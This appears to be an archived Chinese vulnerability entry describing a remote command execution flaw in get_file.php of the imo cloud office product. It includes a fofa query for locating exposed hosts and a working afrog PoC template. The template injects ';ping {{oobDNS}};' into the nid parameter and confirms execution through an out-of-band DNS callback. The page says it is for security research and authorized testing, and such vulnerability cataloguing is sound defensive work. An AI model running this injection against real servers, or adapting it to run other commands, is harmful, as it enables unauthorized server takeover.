---
title: 'imo-get-file-rce: imo 云办公室 get_file.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: imo云办公室
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/imo-get-file-rce.yaml
biupoc_url: https://poc.biu.life/ti/EGIw6M4ByBFP5cOpRp1sBpmQz4rpcUGvlKtetBFZP4IK6rxFEg3skoIOLD1Fn6pGSUVOfSr73hU7IlnTAwMW-ojrhpSP6vqGHNDGy8FRuP05dyFf390VdzpeF47-3lCQ
references:
- https://www.ctfiot.com/78700.html
- https://www.saury.net/2522.html
- https://avd.aliyun.com/detail?id=AVD-2022-1534886
- http://security.zone.ci/aliyun/ali_highrisk/11300.html
- https://www.ddpoc.com/DVB-2021-1132.html
- https://cn-sec.com/archives/3896157.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/vulnerability-wiki/
---

# imo-get-file-rce: imo 云办公室 get_file.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EGIw6M4ByBFP5cOpRp1sBpmQz4rpcUGvlKtetBFZP4IK6rxFEg3skoIOLD1Fn6pGSUVOfSr73hU7IlnTAwMW-ojrhpSP6vqGHNDGy8FRuP05dyFf390VdzpeF47-3lCQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：imo云办公室
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

imo云办公室由上海易睦网络科技有限公司于2007年创立，总部位于上海，imo云办公室管理运营企业即时通讯平台imo，包括对imo的在线支持，故障处理，客户服务等，对imo进行持续研发，提供在线升级等。imo云办公室系统 get_file.php 存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限，导致服务器失陷。fofa: app="iMO-云办公室"

## PoC

```yaml
id: imo-get-file-rce

info:
  name: imo 云办公室 get_file.php 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: false
  description: |-
    imo云办公室由上海易睦网络科技有限公司于2007年创立，总部位于上海，imo云办公室管理运营企业即时通讯平台imo，包括对imo的在线支持，故障处理，客户服务等，对imo进行持续研发，提供在线升级等。imo云办公室系统 get_file.php 存在远程代码执行漏洞，攻击者通过漏洞可以获取服务器权限，导致服务器失陷。
    fofa: app="iMO-云办公室"
  reference:
    - https://mp.weixin.qq.com/s/zW8oOiILwT4mywsrMJN1fQ
  tags: imo,get_file,rce
  created: 2024/01/09

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /file/NDisk/get_file.php?cid=1&nid=;ping%20{{oobDNS}};
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_imo-get-file-rce-imo-云办公室-get-file-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_imo-get-file-rce-imo-云办公室-get-file-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/imo-get-file-rce.yaml
- https://www.ctfiot.com/78700.html
- https://www.saury.net/2522.html
- https://avd.aliyun.com/detail?id=AVD-2022-1534886
- http://security.zone.ci/aliyun/ali_highrisk/11300.html
- https://www.ddpoc.com/DVB-2021-1132.html
- https://cn-sec.com/archives/3896157.html
- https://github.com/Threekiii/Awesome-POC
- https://www.ddosi.org/vulnerability-wiki/
